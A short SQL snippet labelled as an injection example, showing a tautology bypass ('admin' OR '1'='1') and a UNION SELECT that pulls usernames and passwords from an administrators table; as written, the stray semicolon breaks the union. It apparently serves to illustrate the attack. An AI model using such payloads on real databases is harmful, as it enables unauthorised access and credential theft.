-- Dynamic SQL Injection Vector Example
SELECT * FROM users WHERE username = 'admin' OR '1'='1';
UNION SELECT username, password FROM administrators;
